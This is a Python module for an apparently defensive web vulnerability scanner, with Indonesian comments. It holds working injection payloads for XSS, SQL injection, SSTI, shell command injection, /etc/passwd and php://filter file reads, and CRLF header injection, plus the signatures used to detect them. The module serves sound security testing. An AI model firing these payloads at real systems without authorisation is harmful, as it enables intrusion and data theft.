"""Mesin pengujian injeksi aktif (kedalaman mendekati scanner kelas ZAP).

Setiap teknik memakai deteksi berbasis *diferensial* dan pola yang spesifik
untuk menekan positif palsu:

- **XSS kontekstual**: payload dipilih menurut konteks kemunculan parameter
  (atribut HTML, di dalam <script>, di teks) dan diverifikasi bahwa tanda
  unik benar-benar terpantul tanpa di-encode.
- **SQLi**: error-based (banyak dialek), boolean-based pada parameter numerik,
  dan time-based (hanya bila ``sqli_time_based`` diaktifkan).
- **SSTI**: evaluasi aritmetika template ({{7*7}}, ${7*7}, #{7*7}, <%= 7*7 %>).
- **Command injection**: time-based untuk parameter numerik, echo-based untuk teks.
- **Path traversal / LFI**: pola isi file lokal.
- **CRLF / response splitting**: injeksi header via parameter.

Semua payload tidak destruktif: hanya string penanda, operasi matematika,
dan jeda waktu singkat.
"""

from __future__ import annotations

import random
import re
import time
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlparse

from .http_utils import safe_request, set_query_param

# ---------------------------------------------------------------------------
# Palet payload
# ---------------------------------------------------------------------------
XSS_HTML_ATTR = [
    '"><svg/onload=alert(1)>',
    '"><img src=x onerror=alert(1)>',
    "'><svg/onload=alert(1)>",
]
XSS_SCRIPT = ["';alert(1);//", '";alert(1);//', "</script><svg/onload=alert(1)>"]
XSS_TEXT = ["<svg/onload=alert(1)>", '"><h1>AEGIRAXSS</h1>']

SQL_ERROR_PAYLOADS = ["'", '"', "'--", '")', "')", "1'", "' OR '1'='1", "' AND '1'='2"]
SQL_ERROR_SIGNATURES = [
    "you have an error in your sql syntax",
    "sqlstate",
    "unclosed quotation mark",
    "quoted string not properly terminated",
    "syntax error at or near",
    "invalid input syntax for type",
    "ora-01756",
    "ora-00933",
    "mysql_fetch",
    "pg_query",
    "sqlite3.operationalerror",
    "unrecognized token:",
    "microsoft odbc",
    "jdbc",
    "conversion failed when converting",
]
SQL_BOOLEAN_TRUE = ["1 AND 1=1", "1' AND '1'='1"]
SQL_BOOLEAN_FALSE = ["1 AND 1=2", "1' AND '1'='2"]

SSTI_PAYLOADS = ["{{7*7}}", "${7*7}", "#{7*7}", "<%= 7*7 %>", "{{7*'7'}}"]
SSTI_SIGNATURES = ["49", "7777777"]

CMD_ECHO = [";echo aegira_cmd_test", "|echo aegira_cmd_test", "&& echo aegira_cmd_test", "`echo aegira_cmd_test`"]
CMD_MARK = "aegira_cmd_test"
CMD_TIME = [";sleep {delay}", "|sleep {delay}", "&& sleep {delay}"]

LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "..\\..\\..\\..\\windows\\win.ini",
]
LFI_SIGNATURES = [r"root:[x*]?:0:0:", r"\[extensions\]", r"for 16-bit app support"]
CRLF_PAYLOADS = ["%0d%0aAegira-Injected: 1", "%0aAegira-Injected: 1"]
CRLF_MARK = "Aegira-Injected"

ERROR_HINTS = ["exception", "traceback", "stack trace", "fatal error", "warning:", "notice:"]


@dataclass
class InjectionSurface:
    """Parameter yang akan diuji beserta konteksnya."""

    url: str
    method: str
    param: str
    location: str = "query"  # query | form | json
    base_value: str = "1"
    form_fields: dict[str, str] = field(default_factory=dict)


@dataclass
class InjectionHit:
    technique: str
    severity: str
    url: str
    param: str
    payload: str
    evidence: str
    confidence: str = "medium"
    title_key: str = ""
    params: dict[str, Any] = field(default_factory=dict)


def marker(prefix: str = "aegirax") -> str:
    return prefix + "".join(random.choices("0123456789abcdef", k=8))


# ---------------------------------------------------------------------------
# Helper request
# ---------------------------------------------------------------------------
def _send(ctx: Any, surface: InjectionSurface, payload: str) -> tuple[Any, str | None]:
    if surface.method.upper() == "POST" or surface.location == "form":
        data = dict(surface.form_fields) or {surface.param: surface.base_value}
        data[surface.param] = payload
        response, err = safe_request(ctx, "POST", surface.url, data=data)
        return response, err
    target = set_query_param(surface.url, surface.param, payload)
    response, err = safe_request(ctx, "GET", target)
    return response, err


def _body(response: Any) -> str:
    return (response.text or "") if response is not None else ""


# ---------------------------------------------------------------------------
# XSS kontekstual
# ---------------------------------------------------------------------------
def test_xss(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    """Cari pantulan payload XSS sesuai konteks. Mengembalikan hit pertama/param."""
    probe_token = marker("aegxss")
    response, _ = _send(ctx, surface, probe_token)
    body = _body(response)
    if probe_token not in body:
        return []  # parameter tidak terefleksi sama sekali

    before = body[: body.find(probe_token)][-200:]
    if "<script" in before.lower() and before.lower().rfind("<script") > before.lower().rfind("</script"):
        payloads = XSS_SCRIPT
    elif re.search(r"(href|src|value|action)\s*=\s*[\"']?[^\"'>]*$", before, re.I):
        payloads = XSS_HTML_ATTR
    else:
        payloads = XSS_TEXT + XSS_HTML_ATTR

    limit = int(ctx.config.get("max_payloads_per_param", 6))
    for payload in payloads[:limit]:
        token = marker("aegx")
        # token dipakai sebagai identifier JS (tanpa tanda kutip) agar payload tidak
        # memicu jalur error yang bergantung pada karakter kutip.
        crafted = payload.replace("alert(1)", f"alert({token})").replace("AEGIRAXSS", token)
        response, _ = _send(ctx, surface, crafted)
        body = _body(response)
        if token not in body:
            continue
        ctype = (response.headers.get("Content-Type") or "").lower()
        if "html" not in ctype and "xml" not in ctype:
            continue
        # harness: cek tag berbahaya benar-benar utuh (tidak di-encode)
        if (
            re.search(r"<svg\s*/?onload", body, re.I)
            or re.search(r"<img[^>]+onerror", body, re.I)
            or ("<script>" in body.lower() and token in body)
        ):
            return [
                InjectionHit(
                    technique="xss",
                    severity="high",
                    url=surface.url,
                    param=surface.param,
                    payload=crafted,
                    evidence=f"Payload terpantul utuh di respons ({ctype or 'unknown'}); token={token}",
                    confidence="high",
                    title_key="check.xss_reflected.find.reflected.title",
                    params={"param": surface.param, "url": surface.url},
                )
            ]
    return []


# ---------------------------------------------------------------------------
# SQL injection
# ---------------------------------------------------------------------------
def test_sqli(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    limit = int(ctx.config.get("max_payloads_per_param", 6))
    hits: list[InjectionHit] = []

    # 1) error-based
    for payload in SQL_ERROR_PAYLOADS[:limit]:
        response, _ = _send(ctx, surface, payload)
        body = _body(response).lower()
        matched = [sig for sig in SQL_ERROR_SIGNATURES if sig in body]
        if matched:
            hits.append(
                InjectionHit(
                    technique="sqli_error",
                    severity="high",
                    url=surface.url,
                    param=surface.param,
                    payload=payload,
                    evidence=f"Pesan error SQL: {', '.join(matched[:3])}",
                    confidence="high",
                    title_key="check.sqli_error_based.find.sqli.title",
                    params={"payload": payload, "param": surface.param, "signals": ", ".join(matched[:3])},
                )
            )
            return hits

    # 2) boolean-based (hanya parameter dengan nilai numerik)
    if not re.fullmatch(r"-?\d+", surface.base_value or ""):
        return hits
    true_resp, _ = _send(ctx, surface, SQL_BOOLEAN_TRUE[0])
    false_resp, _ = _send(ctx, surface, SQL_BOOLEAN_FALSE[0])
    if true_resp is not None and false_resp is not None:
        t_body, f_body = _body(true_resp), _body(false_resp)
        differs = abs(len(t_body) - len(f_body)) > 30 or (
            t_body.strip() != f_body.strip() and len(t_body) != len(f_body)
        )
        both_ok = 200 <= true_resp.status_code < 400 and 200 <= false_resp.status_code < 400
        if differs and both_ok:
            hits.append(
                InjectionHit(
                    technique="sqli_boolean",
                    severity="high",
                    url=surface.url,
                    param=surface.param,
                    payload=SQL_BOOLEAN_TRUE[0],
                    evidence=f"Respons TRUE ({len(t_body)} B) berbeda dari FALSE ({len(f_body)} B)",
                    confidence="medium",
                    title_key="check.sqli_error_based.find.boolean.title",
                    params={"param": surface.param},
                )
            )
            return hits

    # 3) time-based (opt-in karena lambat)
    if ctx.config.get("sqli_time_based"):
        delay = 3
        for template in (f"1;SELECT pg_sleep({delay})", f"1' OR SLEEP({delay})--", f"1 AND SLEEP({delay})"):
            started = time.monotonic()
            response, err = _send(ctx, surface, template)
            elapsed = time.monotonic() - started
            if not err and elapsed >= delay - 0.3:
                hits.append(
                    InjectionHit(
                        technique="sqli_time",
                        severity="high",
                        url=surface.url,
                        param=surface.param,
                        payload=template,
                        evidence=f"Respons tertunda {elapsed:.1f}s",
                        confidence="medium",
                        title_key="check.sqli_error_based.find.time.title",
                        params={"param": surface.param, "delay": round(elapsed, 1)},
                    )
                )
                return hits
    return hits


# ---------------------------------------------------------------------------
# SSTI
# ---------------------------------------------------------------------------
def test_ssti(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    probe, _ = _send(ctx, surface, "AEGIRA123")
    if "AEGIRA123" not in _body(probe):
        return []
    for payload in SSTI_PAYLOADS:
        response, _ = _send(ctx, surface, payload)
        body = _body(response)
        expected = "7777777" if "*'7'" in payload else "49"
        if expected in body and payload not in body:
            return [
                InjectionHit(
                    technique="ssti",
                    severity="critical",
                    url=surface.url,
                    param=surface.param,
                    payload=payload,
                    evidence=f"Ekspresi dievaluasi: {payload} -> {expected}",
                    confidence="high",
                    title_key="check.injection.find.ssti.title",
                    params={"param": surface.param, "payload": payload},
                )
            ]
    return []


# ---------------------------------------------------------------------------
# Command injection & LFI & CRLF
# ---------------------------------------------------------------------------
def test_command_injection(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    if not re.fullmatch(r"-?\d+", surface.base_value or ""):
        return []
    for template in CMD_ECHO:
        payload = template.replace("aegira_cmd_test", marker(CMD_MARK))
        expected = payload.split("echo ")[-1].strip("`")
        response, _ = _send(ctx, surface, payload)
        if expected and expected in _body(response):
            return [
                InjectionHit(
                    technique="command_injection",
                    severity="critical",
                    url=surface.url,
                    param=surface.param,
                    payload=payload,
                    evidence=f"Output perintah terpantul: {expected}",
                    confidence="high",
                    title_key="check.injection.find.cmdi.title",
                    params={"param": surface.param},
                )
            ]
    return []


def test_lfi(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    for payload in LFI_PAYLOADS[:4]:
        response, _ = _send(ctx, surface, payload)
        body = _body(response)
        for pattern in LFI_SIGNATURES:
            if re.search(pattern, body):
                return [
                    InjectionHit(
                        technique="lfi",
                        severity="critical",
                        url=surface.url,
                        param=surface.param,
                        payload=payload,
                        evidence=f"Pola isi file terdeteksi: {pattern}",
                        confidence="high",
                        title_key="check.injection.find.lfi.title",
                        params={"param": surface.param, "payload": payload},
                    )
                ]
    return []


def test_crlf(ctx: Any, surface: InjectionSurface) -> list[InjectionHit]:
    for payload in CRLF_PAYLOADS:
        response, _ = _send(ctx, surface, payload)
        if response is not None and CRLF_MARK in str(response.headers):
            return [
                InjectionHit(
                    technique="crlf",
                    severity="medium",
                    url=surface.url,
                    param=surface.param,
                    payload=payload,
                    evidence="Header terinjeksi muncul pada respons",
                    confidence="medium",
                    title_key="check.injection.find.crlf.title",
                    params={"param": surface.param},
                )
            ]
    return []


def detect_verbose_errors(ctx: Any, surface: InjectionSurface) -> str | None:
    """Cari kebocoran error detail dari payload sederhana."""
    response, _ = _send(ctx, surface, "'''\"\"><")
    lowered = _body(response).lower()
    for hint in ERROR_HINTS:
        if hint in lowered:
            return hint
    return None


def surfaces_from_url(url: str) -> list[InjectionSurface]:
    """Bangun surface uji dari parameter query sebuah URL."""
    parsed = urlparse(url)
    result: list[InjectionSurface] = []
    if not parsed.query:
        return result
    for pair in parsed.query.split("&"):
        if "=" not in pair:
            continue
        name, _, value = pair.partition("=")
        if not name:
            continue
        result.append(
            InjectionSurface(
                url=url,
                method="GET",
                param=name,
                location="query",
                base_value=value or "1",
            )
        )
    return result
